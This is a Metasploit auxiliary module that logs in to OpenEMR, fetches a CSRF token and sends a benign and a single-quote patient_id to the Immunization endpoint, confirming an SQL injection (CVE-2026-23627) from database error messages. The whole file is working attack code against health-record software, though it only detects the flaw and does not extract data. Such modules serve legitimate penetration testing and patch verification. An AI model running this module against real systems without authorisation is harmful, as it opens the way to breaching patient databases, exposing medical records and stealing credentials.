##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  # Server error markers that indicate the patient_id value reached SQL unescaped.
  ERROR_MARKERS = [
    'SQL Statement failed',
    'you have an error',
    'SQL syntax',
    'query failed',
    'sqlstate',
    'exception'
  ].freeze

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 SQLi (CVE-2026-23627)',
        'Description' => %q{
          OpenEMR is a free and open source electronic health records and medical
          practice management application. Prior to version 8.0.0, an SQL injection
          vulnerability in the Immunization module allows any authenticated user to
          execute arbitrary SQL queries, leading to complete database compromise,
          PHI exfiltration, credential theft, and potential remote code execution.
          The vulnerability exists because user-supplied patient_id values are
          directly concatenated into SQL WHERE clauses without parameterization or
          escaping. Version 8.0.0 patches the issue. This module authenticates to
          OpenEMR and confirms the injection with an error-based differential: a
          benign numeric patient_id returns a normal page, while a patient_id
          containing a single quote triggers a SQL statement failure, proving the
          value reaches SQL unescaped.
        },
        'Author' => [
          'Rezwanul Haque', # original PoC / synthesis
          'AMENDER'         # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-23627']
        ],
        'DisclosureDate' => 'Feb 25, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'Username to authenticate with', 'clinician']),
        OptString.new('PASSWORD', [true, 'Password to authenticate with', 'clinician']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptInt.new('PATIENT_ID', [true, 'Base patient_id to inject against', 1])
      ]
    )
  end

  # Fetch a CSRF token (csrf_token_form) from a token source page.
  def fetch_csrf_token(cookies)
    sources = [
      normalize_uri(target_uri.path, 'interface', 'main', 'finder', 'dynamic_finder.php')
    ]

    sources.each do |uri|
      res = send_request_cgi(
        'method' => 'GET',
        'uri' => uri,
        'cookie' => cookies,
        'vars_get' => { 'site' => datastore['SITE'] }
      )
      next unless res && res.body

      if res.body =~ /name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/im
        return Regexp.last_match(1)
      end

      if res.body =~ /value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/im
        return Regexp.last_match(1)
      end
    end

    nil
  end

  # Seed the PHP session, authenticate, and finalize the two-phase login.
  # Returns threaded cookies on success, nil on failure.
  def authenticate
    # (a) Seed the PHP session
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login_screen.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )

    unless res
      print_error('No response seeding the login session')
      return nil
    end

    cookies = res.get_cookies

    # (b) POST the login
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response to the login request')
      return nil
    end

    location = res.headers['Location'].to_s
    body = res.body.to_s

    if location =~ /login_screen\.php/i || location =~ /error=1/i ||
       body =~ /There was a problem with your login/i
      print_error('Authentication failed (bad credentials or site)')
      return nil
    end

    unless [200, 301, 302, 303].include?(res.code)
      print_error("Unexpected login response code: #{res.code}")
      return nil
    end

    # Session id rotates after login
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.nil? || new_cookies.empty?

    # (c) Two-phase login: follow the token_main redirect to finalize the session
    if location =~ /token_main/i
      final_uri =
        if location =~ %r{^https?://}i
          URI(location).request_uri
        elsif location.start_with?('/')
          location
        else
          normalize_uri(target_uri.path, 'interface', 'main', location)
        end

      res = send_request_cgi(
        'method' => 'GET',
        'uri' => final_uri,
        'cookie' => cookies
      )

      if res
        new_cookies = res.get_cookies
        cookies = new_cookies unless new_cookies.nil? || new_cookies.empty?
      end
    end

    print_good("Authenticated as #{datastore['USERNAME']}")
    cookies
  end

  # Request the vulnerable Immunization Zend module endpoint with a patient_id value.
  # The vulnerable code concatenates the comma-split POST patient_id directly into
  # the SQL WHERE clause (p.pid = ('<val>') ...) with no escaping, so a POST is used.
  def probe(cookies, csrf, patient_id)
    vars_post = { 'patient_id' => patient_id }
    vars_post['csrf_token_form'] = csrf if csrf

    send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'modules', 'zend_modules', 'public', 'immunization'),
      'cookie' => cookies,
      'vars_get' => { 'site' => datastore['SITE'] },
      'vars_post' => vars_post
    )
  end

  # Return the first SQL-error marker found in the body (original casing), or nil.
  def sql_error_excerpt(body)
    return nil if body.nil? || body.empty?

    ERROR_MARKERS.each do |marker|
      idx = body.downcase.index(marker.downcase)
      next unless idx

      return body[idx, 300].to_s.strip
    end

    nil
  end

  def run
    cookies = authenticate
    return unless cookies

    csrf = fetch_csrf_token(cookies)
    vprint_status("CSRF token: #{csrf.inspect}")

    fail_markers = [
      'Not authorized',
      'Access denied',
      'unauthorized',
      'You are not authorized',
      'Site ID is missing'
    ]

    # (1) Benign baseline: a plain numeric patient_id must NOT raise a SQL error.
    benign = datastore['PATIENT_ID'].to_s
    benign_res = probe(cookies, csrf, benign)
    unless benign_res
      print_error('No response from the vulnerable endpoint (benign probe)')
      return
    end

    benign_body = benign_res.body.to_s
    benign_error = sql_error_excerpt(benign_body)

    if benign_error
      print_error("Benign patient_id already produced a SQL error (#{benign_error[0, 80]}); differential inconclusive")
      return
    end

    fail_markers.each do |fm|
      if benign_body =~ /#{Regexp.escape(fm)}/i
        print_error("Request rejected (#{fm}); session not authorized for the Immunization module")
        return
      end
    end

    # (2) Injected request: a single quote in patient_id breaks the SQL syntax,
    # forcing a statement failure when the value is concatenated unescaped.
    injected = "#{benign}'"
    injected_res = probe(cookies, csrf, injected)
    unless injected_res
      print_error('No response from the vulnerable endpoint (injected probe)')
      return
    end

    injected_body = injected_res.body.to_s
    evidence = sql_error_excerpt(injected_body)

    unless evidence
      print_error('Injected patient_id did not trigger a SQL error; target does not appear vulnerable')
      return
    end

    print_good('SQL injection confirmed in OpenEMR Immunization module (CVE-2026-23627)')
    print_good("Injected patient_id: #{injected.inspect}")
    print_good("Evidence: #{evidence}")

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: 'OpenEMR Immunization SQL Injection (CVE-2026-23627)',
      refs: references,
      info: "patient_id SQLi confirmed: a single quote triggered a SQL statement failure (#{evidence[0, 120]})"
    )
  end
end
